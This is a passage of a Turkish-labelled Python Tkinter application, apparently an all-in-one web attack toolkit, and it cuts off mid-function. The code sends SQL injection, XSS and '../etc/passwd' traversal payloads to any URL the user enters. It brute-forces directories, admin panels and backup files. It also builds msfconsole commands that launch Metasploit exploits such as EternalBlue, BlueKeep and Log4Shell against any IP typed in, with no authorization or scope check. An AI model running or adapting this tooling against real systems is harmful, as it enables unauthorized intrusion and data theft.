        sqli_main = tk.Frame(sqli_frame, bg='#2a2a2a')
        sqli_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(sqli_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.sqli_target = tk.Entry(sqli_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.sqli_target.pack(fill=tk.X, pady=5)
        
        tk.Label(sqli_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.sqli_tool = ttk.Combobox(sqli_main, values=[
            "Varsayılan (Python)", "SQLmap (Harici)", "jSQL (Harici)", "Havij (Harici)"
        ], width=30)
        self.sqli_tool.pack(anchor='w', pady=5)
        self.sqli_tool.set("Varsayılan (Python)")
        
        btn_frame_sqli = tk.Frame(sqli_main, bg='#2a2a2a')
        btn_frame_sqli.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_sqli, text="🔍 SQLi TESTİ", command=self.run_sqli_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.sqli_result = scrolledtext.ScrolledText(sqli_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.sqli_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- XSS -----
        xss_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(xss_frame, text="⚠️ XSS")
        
        xss_main = tk.Frame(xss_frame, bg='#2a2a2a')
        xss_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(xss_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.xss_target = tk.Entry(xss_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.xss_target.pack(fill=tk.X, pady=5)
        
        tk.Label(xss_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.xss_tool = ttk.Combobox(xss_main, values=[
            "Varsayılan (Python)", "XSStrike (Harici)", "Dalfox (Harici)", "XSpear (Harici)"
        ], width=30)
        self.xss_tool.pack(anchor='w', pady=5)
        self.xss_tool.set("Varsayılan (Python)")
        
        btn_frame_xss = tk.Frame(xss_main, bg='#2a2a2a')
        btn_frame_xss.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_xss, text="🔍 XSS TESTİ", command=self.run_xss_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.xss_result = scrolledtext.ScrolledText(xss_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.xss_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- LFI/RFI -----
        lfi_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(lfi_frame, text="📂 LFI/RFI")
        
        lfi_main = tk.Frame(lfi_frame, bg='#2a2a2a')
        lfi_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(lfi_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.lfi_target = tk.Entry(lfi_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.lfi_target.pack(fill=tk.X, pady=5)
        
        tk.Label(lfi_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.lfi_tool = ttk.Combobox(lfi_main, values=[
            "Varsayılan (Python)", "LFISuite (Harici)", "Kadimus (Harici)"
        ], width=30)
        self.lfi_tool.pack(anchor='w', pady=5)
        self.lfi_tool.set("Varsayılan (Python)")
        
        btn_frame_lfi = tk.Frame(lfi_main, bg='#2a2a2a')
        btn_frame_lfi.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_lfi, text="🔍 LFI TESTİ", command=self.run_lfi_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.lfi_result = scrolledtext.ScrolledText(lfi_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.lfi_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- DIRECTORY BRUTEFORCE -----
        dirb_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(dirb_frame, text="📁 Directory Bruteforce")
        
        dirb_main = tk.Frame(dirb_frame, bg='#2a2a2a')
        dirb_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(dirb_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.dirb_target = tk.Entry(dirb_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.dirb_target.pack(fill=tk.X, pady=5)
        
        tk.Label(dirb_main, text="Wordlist:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.dirb_wordlist = tk.Entry(dirb_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.dirb_wordlist.pack(fill=tk.X, pady=5)
        self.dirb_wordlist.insert(0, "common.txt")
        
        tk.Label(dirb_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.dirb_tool = ttk.Combobox(dirb_main, values=[
            "Varsayılan (Python)", "Dirb (Harici)", "Gobuster (Harici)", "Dirsearch (Harici)", "FFUF (Harici)"
        ], width=30)
        self.dirb_tool.pack(anchor='w', pady=5)
        self.dirb_tool.set("Varsayılan (Python)")
        
        btn_frame_dirb = tk.Frame(dirb_main, bg='#2a2a2a')
        btn_frame_dirb.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_dirb, text="🔍 DİZİN TARA", command=self.run_dirb_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.dirb_result = scrolledtext.ScrolledText(dirb_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.dirb_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- ADMIN PANEL FINDER -----
        admin_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(admin_frame, text="👑 Admin Panel Finder")
        
        admin_main = tk.Frame(admin_frame, bg='#2a2a2a')
        admin_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(admin_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.admin_target = tk.Entry(admin_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.admin_target.pack(fill=tk.X, pady=5)
        
        tk.Label(admin_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.admin_tool = ttk.Combobox(admin_main, values=[
            "Varsayılan (Python)", "Admin Finder (Harici)", "CMSmap (Harici)"
        ], width=30)
        self.admin_tool.pack(anchor='w', pady=5)
        self.admin_tool.set("Varsayılan (Python)")
        
        btn_frame_admin = tk.Frame(admin_main, bg='#2a2a2a')
        btn_frame_admin.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_admin, text="🔍 ADMIN PANEL ARA", command=self.run_admin_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.admin_result = scrolledtext.ScrolledText(admin_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.admin_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- BACKUP SCANNER -----
        backup_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(backup_frame, text="💾 Backup Scanner")
        
        backup_main = tk.Frame(backup_frame, bg='#2a2a2a')
        backup_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(backup_main, text="Hedef URL:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.backup_target = tk.Entry(backup_main, bg='black', fg='white', width=60, font=('Consolas', 10))
        self.backup_target.pack(fill=tk.X, pady=5)
        
        tk.Label(backup_main, text="Kullanılacak Araç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.backup_tool = ttk.Combobox(backup_main, values=[
            "Varsayılan (Python)", "Dirstalk (Harici)", "Dirhunt (Harici)"
        ], width=30)
        self.backup_tool.pack(anchor='w', pady=5)
        self.backup_tool.set("Varsayılan (Python)")
        
        btn_frame_backup = tk.Frame(backup_main, bg='#2a2a2a')
        btn_frame_backup.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_backup, text="🔍 BACKUP ARA", command=self.run_backup_test, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        self.backup_result = scrolledtext.ScrolledText(backup_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.backup_result.pack(fill=tk.BOTH, expand=True, pady=5)
    
    # ========== WEB TEST FONKSİYONLARI ==========
    
    def run_sqli_test(self):
        target = self.sqli_target.get().strip()
        if not target:
            self.sqli_result.delete(1.0, tk.END)
            self.sqli_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        tool = self.sqli_tool.get()
        self.sqli_result.delete(1.0, tk.END)
        self.sqli_result.insert(tk.END, f"SQLi testi başlatıldı...\nHedef: {target}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.sqli_test_python(target)
            elif tool == "SQLmap (Harici)":
                results = self.run_sqlmap_web(target)
            elif tool == "jSQL (Harici)":
                results = ["jSQL aracı için: java -jar jsql-injection-v0.83.jar"]
            elif tool == "Havij (Harici)":
                results = ["Havij Windows uygulamasıdır, manuel çalıştırın"]
            
            for result in results:
                self.sqli_result.insert(tk.END, result + "\n")
            self.log(f"SQLi testi tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def sqli_test_python(self, target):
        results = []
        payloads = ["'", "\"", "' OR '1'='1", "' OR '1'='1--", "1' AND '1'='1", "1' AND '1'='2"]
        test_urls = [f"{target}/index.php?id=1", f"{target}/product.php?id=1", f"{target}/page.php?id=1"]
        
        for url in test_urls:
            for payload in payloads:
                try:
                    test_url = url.replace("=1", f"={payload}")
                    resp = self.session.get(test_url, timeout=self.settings["timeout"])
                    sql_errors = ["mysql", "sql syntax", "sqlite", "postgresql", "ora-"]
                    for error in sql_errors:
                        if error in resp.text.lower():
                            results.append(f"[!] SQLi ZAFİYET: {test_url}")
                            self.vulnerabilities.append({"type": "SQLi", "url": test_url, "risk": "high"})
                            return results
                except:
                    pass
        results.append("SQLi zafiyeti bulunamadı.")
        return results
    
    def run_sqlmap_web(self, target):
        results = []
        try:
            cmd = ["sqlmap", "-u", target, "--batch", "--level=1", "--threads=5"]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            if proc.stdout:
                for line in proc.stdout.splitlines():
                    if "[INFO]" in line or "[WARNING]" in line or "Parameter" in line:
                        results.append(line)
            else:
                results.append("SQLmap ile sonuç alınamadı.")
        except FileNotFoundError:
            results.append("SQLmap bulunamadı! Kurulum: pip install sqlmap")
        except Exception as e:
            results.append(f"SQLmap hatası: {e}")
        return results
    
    def run_xss_test(self):
        target = self.xss_target.get().strip()
        if not target:
            self.xss_result.delete(1.0, tk.END)
            self.xss_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        tool = self.xss_tool.get()
        self.xss_result.delete(1.0, tk.END)
        self.xss_result.insert(tk.END, f"XSS testi başlatıldı...\nHedef: {target}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.xss_test_python(target)
            elif tool == "XSStrike (Harici)":
                results = self.run_xsstrike_web(target)
            elif tool == "Dalfox (Harici)":
                results = ["Dalfox: go install github.com/hahwul/dalfox/v2@latest"]
            elif tool == "XSpear (Harici)":
                results = ["XSpear: gem install XSpear"]
            
            for result in results:
                self.xss_result.insert(tk.END, result + "\n")
            self.log(f"XSS testi tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def xss_test_python(self, target):
        results = []
        payloads = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)"]
        test_params = ["q", "search", "s", "id"]
        
        for param in test_params:
            for payload in payloads:
                try:
                    url = f"{target}/search?{param}={payload}"
                    resp = self.session.get(url, timeout=self.settings["timeout"])
                    if payload in resp.text:
                        results.append(f"[!] XSS ZAFİYET: {url}")
                        self.vulnerabilities.append({"type": "XSS", "url": url, "risk": "medium"})
                        return results
                except:
                    pass
        results.append("XSS zafiyeti bulunamadı.")
        return results
    
    def run_xsstrike_web(self, target):
        results = []
        try:
            cmd = ["xsstrike", "-u", target]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
            if proc.stdout:
                for line in proc.stdout.splitlines():
                    if "Payload" in line or "Parameter" in line or "Vulnerable" in line:
                        results.append(line)
            else:
                results.append("XSStrike ile sonuç alınamadı.")
        except FileNotFoundError:
            results.append("XSStrike bulunamadı! Kurulum: pip install xsstrike")
        except Exception as e:
            results.append(f"XSStrike hatası: {e}")
        return results
    
    def run_lfi_test(self):
        target = self.lfi_target.get().strip()
        if not target:
            self.lfi_result.delete(1.0, tk.END)
            self.lfi_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        tool = self.lfi_tool.get()
        self.lfi_result.delete(1.0, tk.END)
        self.lfi_result.insert(tk.END, f"LFI testi başlatıldı...\nHedef: {target}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.lfi_test_python(target)
            elif tool == "LFISuite (Harici)":
                results = ["LFISuite: git clone https://github.com/D35m0nd142/LFISuite.git"]
            elif tool == "Kadimus (Harici)":
                results = ["Kadimus: git clone https://github.com/P0cL4bs/Kadimus.git"]
            
            for result in results:
                self.lfi_result.insert(tk.END, result + "\n")
            self.log(f"LFI testi tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def lfi_test_python(self, target):
        results = []
        payloads = ["../../../../etc/passwd", "../../../etc/passwd", "/etc/passwd"]
        test_urls = [f"{target}/page?file=", f"{target}/index.php?page="]
        
        for url in test_urls:
            for payload in payloads:
                try:
                    test_url = url + payload
                    resp = self.session.get(test_url, timeout=self.settings["timeout"])
                    if "root:" in resp.text or "bin/bash" in resp.text:
                        results.append(f"[!] LFI ZAFİYET: {test_url}")
                        self.vulnerabilities.append({"type": "LFI", "url": test_url, "risk": "high"})
                        return results
                except:
                    pass
        results.append("LFI zafiyeti bulunamadı.")
        return results
    
    def run_dirb_test(self):
        target = self.dirb_target.get().strip()
        if not target:
            self.dirb_result.delete(1.0, tk.END)
            self.dirb_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        wordlist = self.dirb_wordlist.get().strip()
        tool = self.dirb_tool.get()
        self.dirb_result.delete(1.0, tk.END)
        self.dirb_result.insert(tk.END, f"Dizin taraması başlatıldı...\nHedef: {target}\nWordlist: {wordlist}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.dirb_test_python(target)
            elif tool == "Dirb (Harici)":
                results = self.run_dirb(target, wordlist)
            elif tool == "Gobuster (Harici)":
                results = self.run_gobuster(target, wordlist)
            elif tool == "Dirsearch (Harici)":
                results = self.run_dirsearch(target)
            elif tool == "FFUF (Harici)":
                results = ["FFUF: go install github.com/ffuf/ffuf@latest"]
            
            for result in results:
                self.dirb_result.insert(tk.END, result + "\n")
            self.log(f"Dizin taraması tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def dirb_test_python(self, target):
        results = []
        dirs = ["admin", "login", "wp-admin", "backup", "uploads", "config", "database", "sql"]
        
        for d in dirs:
            try:
                url = f"{target}/{d}"
                resp = self.session.get(url, timeout=self.settings["timeout"])
                if resp.status_code == 200:
                    results.append(f"[+] Dizin bulundu: {url}")
                elif resp.status_code == 403:
                    results.append(f"[-] Yasak: {url}")
            except:
                pass
        
        if not results:
            results.append("Dizin bulunamadı.")
        return results
    
    def run_dirb(self, target, wordlist):
        results = []
        try:
            cmd = ["dirb", target, wordlist, "-r"]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            if proc.stdout:
                for line in proc.stdout.splitlines():
                    if "CODE:200" in line or "CODE:403" in line or "DIRECTORY" in line:
                        results.append(line)
            else:
                results.append("Dirb ile sonuç alınamadı.")
        except FileNotFoundError:
            results.append("Dirb bulunamadı! Windows için: https://sourceforge.net/projects/dirb/")
        except Exception as e:
            results.append(f"Dirb hatası: {e}")
        return results
    
    def run_gobuster(self, target, wordlist):
        results = []
        try:
            cmd = ["gobuster", "dir", "-u", target, "-w", wordlist, "-t", "10"]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            if proc.stdout:
                for line in proc.stdout.splitlines():
                    if "Status: 200" in line or "Status: 403" in line:
                        results.append(line)
            else:
                results.append("Gobuster ile sonuç alınamadı.")
        except FileNotFoundError:
            results.append("Gobuster bulunamadı! Kurulum: go install github.com/OJ/gobuster/v3@latest")
        except Exception as e:
            results.append(f"Gobuster hatası: {e}")
        return results
    
    def run_dirsearch(self, target):
        results = []
        try:
            cmd = ["dirsearch", "-u", target, "-e", "php,html,txt", "-t", "10", "-s"]
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            if proc.stdout:
                for line in proc.stdout.splitlines():
                    if "200" in line or "403" in line:
                        results.append(line)
            else:
                results.append("Dirsearch ile sonuç alınamadı.")
        except FileNotFoundError:
            results.append("Dirsearch bulunamadı! Kurulum: git clone https://github.com/maurosoria/dirsearch.git")
        except Exception as e:
            results.append(f"Dirsearch hatası: {e}")
        return results
    
    def run_admin_test(self):
        target = self.admin_target.get().strip()
        if not target:
            self.admin_result.delete(1.0, tk.END)
            self.admin_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return        
        tool = self.admin_tool.get()
        self.admin_result.delete(1.0, tk.END)
        self.admin_result.insert(tk.END, f"Admin panel araması başlatıldı...\nHedef: {target}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.admin_test_python(target)
            elif tool == "Admin Finder (Harici)":
                results = ["Admin Finder: https://github.com/TheRook/Dirble"]
            elif tool == "CMSmap (Harici)":
                results = ["CMSmap: git clone https://github.com/Dionach/CMSmap.git"]
            
            for result in results:
                self.admin_result.insert(tk.END, result + "\n")
            self.log(f"Admin panel araması tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def admin_test_python(self, target):
        results = []
        paths = ["admin", "administrator", "admin/login", "wp-admin", "admincp", "cpanel", "dashboard", "login", "panel"]
        
        for path in paths:
            url = f"{target}/{path}"
            try:
                resp = self.session.get(url, timeout=self.settings["timeout"])
                if resp.status_code == 200:
                    results.append(f"[+] Admin panel: {url}")
            except:
                pass
        
        if not results:
            results.append("Admin panel bulunamadı.")
        return results
    
    def run_backup_test(self):
        target = self.backup_target.get().strip()
        if not target:
            self.backup_result.delete(1.0, tk.END)
            self.backup_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        tool = self.backup_tool.get()
        self.backup_result.delete(1.0, tk.END)
        self.backup_result.insert(tk.END, f"Backup dosyası araması başlatıldı...\nHedef: {target}\nAraç: {tool}\n\n")
        
        def run():
            results = []
            if tool == "Varsayılan (Python)":
                results = self.backup_test_python(target)
            elif tool == "Dirstalk (Harici)":
                results = ["Dirstalk: go install github.com/six2dez/dirstalk@latest"]
            elif tool == "Dirhunt (Harici)":
                results = ["Dirhunt: pip install dirhunt"]
            
            for result in results:
                self.backup_result.insert(tk.END, result + "\n")
            self.log(f"Backup araması tamamlandı", "SUCCESS")
        
        threading.Thread(target=run, daemon=True).start()
    
    def backup_test_python(self, target):
        results = []
        extensions = [".bak", ".backup", ".old", ".sql", ".zip", ".tar.gz", ".7z"]
        names = ["backup", "db_backup", "database", "dump", "old", "config"]
        
        for name in names:
            for ext in extensions:
                url = f"{target}/{name}{ext}"
                try:
                    resp = self.session.get(url, timeout=self.settings["timeout"])
                    if resp.status_code == 200:
                        results.append(f"[!] Backup bulundu: {url}")
                        self.vulnerabilities.append({"type": "Backup File", "url": url, "risk": "medium"})
                except:
                    pass
        
        if not results:
            results.append("Backup dosyası bulunamadı.")
        return results
    
    # ========== EXPLOIT SEKMESİ ==========
    
    def create_exploit_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="💣 Exploit")
        
        main_frame = tk.Frame(tab, bg='#2a2a2a')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tool_notebook = ttk.Notebook(main_frame)
        tool_notebook.pack(fill=tk.BOTH, expand=True)
        
        # ----- NUCLEI VULNERABILITY SCANNER -----
        nuclei_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(nuclei_frame, text="🔬 Nuclei Scanner")
        
        nuclei_main = tk.Frame(nuclei_frame, bg='#2a2a2a')
        nuclei_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(nuclei_main, text="Hedef URL/Domain:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.nuclei_target = tk.Entry(nuclei_main, bg='black', fg='white', width=50, font=('Consolas', 10))
        self.nuclei_target.pack(fill=tk.X, pady=5)
        
        tk.Label(nuclei_main, text="Şablon Tipi:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.nuclei_template = ttk.Combobox(nuclei_main, values=[
            "critical", "high", "medium", "low", "all", 
            "cves", "technologies", "misconfiguration", "exposures"
        ], width=20)
        self.nuclei_template.pack(anchor='w', pady=5)
        self.nuclei_template.set("critical")
        
        btn_frame_n = tk.Frame(nuclei_main, bg='#2a2a2a')
        btn_frame_n.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_n, text="🔬 NUCLEI TARAMASI", command=self.run_nuclei_scan, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=25).pack(side=tk.LEFT, padx=5)
        
        self.nuclei_result = scrolledtext.ScrolledText(nuclei_main, bg='black', fg='#00ff00', height=15, font=('Consolas', 9))
        self.nuclei_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- AUTO EXPLOIT (Metasploit) -----
        msf_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(msf_frame, text="🎯 Auto Exploit")
        
        msf_main = tk.Frame(msf_frame, bg='#2a2a2a')
        msf_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(msf_main, text="Hedef IP:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.msf_target = tk.Entry(msf_main, bg='black', fg='white', width=50, font=('Consolas', 10))
        self.msf_target.pack(fill=tk.X, pady=5)
        
        tk.Label(msf_main, text="Exploit Seç:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.msf_exploit = ttk.Combobox(msf_main, values=[
            "Auto (Otomatik)", "MS17-010 (EternalBlue)", "CVE-2017-5638 (Struts2)", 
            "CVE-2017-0143 (SMB)", "CVE-2019-0708 (BlueKeep)", "CVE-2021-44228 (Log4Shell)",
            "CVE-2014-0160 (Heartbleed)", "CVE-2017-12615 (Tomcat)", "CVE-2018-7600 (Drupalgeddon2)"
        ], width=40)
        self.msf_exploit.pack(anchor='w', pady=5)
        self.msf_exploit.set("Auto (Otomatik)")
        
        btn_frame_m = tk.Frame(msf_main, bg='#2a2a2a')
        btn_frame_m.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_m, text="🎯 AUTO EXPLOIT", command=self.run_auto_exploit, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=25).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame_m, text="📁 MSF Payload Gen", command=self.generate_msf_payload, 
                 bg='#0066aa', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        
        self.msf_result = scrolledtext.ScrolledText(msf_main, bg='black', fg='#00ff00', height=15, font=('Consolas', 9))
        self.msf_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- KNOWN EXPLOITS DB -----
        exploitdb_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(exploitdb_frame, text="📚 Exploit DB")
        
        exploitdb_main = tk.Frame(exploitdb_frame, bg='#2a2a2a')
        exploitdb_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tk.Label(exploitdb_main, text="CVE ID veya Açıklama:", fg='white', bg='#2a2a2a', font=('Arial', 10, 'bold')).pack(anchor='w', pady=5)
        self.exploit_search = tk.Entry(exploitdb_main, bg='black', fg='white', width=50, font=('Consolas', 10))
        self.exploit_search.pack(fill=tk.X, pady=5)
        
        btn_frame_e = tk.Frame(exploitdb_main, bg='#2a2a2a')
        btn_frame_e.pack(fill=tk.X, pady=10)
        tk.Button(btn_frame_e, text="🔍 EXPLOIT ARA", command=self.search_exploit_db, 
                 bg='#cc0000', fg='white', font=('Arial', 11, 'bold'), width=20).pack(side=tk.LEFT, padx=5)
        
        self.exploit_result = scrolledtext.ScrolledText(exploitdb_main, bg='black', fg='#00ff00', height=15, font=('Consolas', 9))
        self.exploit_result.pack(fill=tk.BOTH, expand=True, pady=5)
        
        # ----- WEB EXPLOITLER -----
        webexploit_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(webexploit_frame, text="🌐 Web Exploits")
        
        webexploit_main = tk.Frame(webexploit_frame, bg='#2a2a2a')
        webexploit_main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        web_buttons = [
            ("SQLmap (Harici)", self.run_sqlmap),
            ("XSStrike (Harici)", self.run_xsstrike),
            ("Commix (Harici)", self.run_commix),
            ("Hydra (Bruteforce)", self.run_hydra),
            ("John (Hash Crack)", self.run_john),
            ("Searchsploit", self.run_searchsploit),
            ("Nikto Scanner", self.run_nikto),
            ("WPScan", self.run_wpscan)
        ]
        
        for i, (text, cmd) in enumerate(web_buttons):
            btn = tk.Button(webexploit_main, text=text, command=cmd, bg='#3a3a3a', fg='white',
                           width=25, height=1, relief=tk.RAISED)
            btn.grid(row=i//2, column=i%2, padx=5, pady=5, sticky='ew')
        
        self.webexploit_result = scrolledtext.ScrolledText(webexploit_main, bg='black', fg='#00ff00', height=12, font=('Consolas', 9))
        self.webexploit_result.grid(row=4, column=0, columnspan=2, sticky='ew', pady=10)
        
        for c in range(2):
            webexploit_main.columnconfigure(c, weight=1)
    
    # ========== EXPLOIT FONKSİYONLARI ==========
    
    def run_nuclei_scan(self):
        target = self.nuclei_target.get().strip()
        if not target:
            self.nuclei_result.delete(1.0, tk.END)
            self.nuclei_result.insert(tk.END, "Lütfen bir hedef URL girin!")
            return
        
        template = self.nuclei_template.get()
        self.nuclei_result.delete(1.0, tk.END)
        self.nuclei_result.insert(tk.END, f"Nuclei taraması başlatıldı...\nHedef: {target}\nŞablon: {template}\n\n")
        
        def run():
            try:
                cmd = ["nuclei", "-u", target, "-t", template, "-silent"]
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
                if proc.stdout:
                    for line in proc.stdout.splitlines():
                        self.nuclei_result.insert(tk.END, line + "\n")
                else:
                    self.nuclei_result.insert(tk.END, "Zafiyet bulunamadı.\n")
            except FileNotFoundError:
                self.nuclei_result.insert(tk.END, "Nuclei bulunamadı! Kurulum: go install -v github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest\n")
            except subprocess.TimeoutExpired:
                self.nuclei_result.insert(tk.END, "Nuclei zaman aşımına uğradı.\n")
            except Exception as e:
                self.nuclei_result.insert(tk.END, f"Hata: {e}\n")
        
        threading.Thread(target=run, daemon=True).start()
        self.log(f"Nuclei taraması başlatıldı: {target}", "INFO")
    
    def run_auto_exploit(self):
        target = self.msf_target.get().strip()
        exploit = self.msf_exploit.get()
        
        if not target:
            self.msf_result.delete(1.0, tk.END)
            self.msf_result.insert(tk.END, "Lütfen bir hedef IP girin!")
            return
        
        self.msf_result.delete(1.0, tk.END)
        self.msf_result.insert(tk.END, f"Exploit başlatılıyor...\nHedef: {target}\nExploit: {exploit}\n\n")
        
        def run():
            exploit_map = {
                "MS17-010 (EternalBlue)": "exploit/windows/smb/ms17_010_eternalblue",
                "CVE-2017-5638 (Struts2)": "exploit/multi/http/struts2_content_type_ognl",
                "CVE-2017-0143 (SMB)": "exploit/windows/smb/ms17_010_psexec",
                "CVE-2019-0708 (BlueKeep)": "exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
                "CVE-2021-44228 (Log4Shell)": "exploit/multi/http/log4shell_header_injection",
                "CVE-2014-0160 (Heartbleed)": "auxiliary/scanner/ssl/openssl_heartbleed",
                "CVE-2017-12615 (Tomcat)": "exploit/multi/http/tomcat_jsp_upload_bypass",
                "CVE-2018-7600 (Drupalgeddon2)": "exploit/multi/http/drupal_drupageddon2"
            }
            
            if exploit in exploit_map:
                msf_cmd = f"msfconsole -q -x 'use {exploit_map[exploit]}; set RHOSTS {target}; run; exit'"
                self.msf_result.insert(tk.END, f"MSF Komutu: {msf_cmd}\n")
                self.msf_result.insert(tk.END, "Metasploit framework kurulu olmalıdır.\n")
            else:
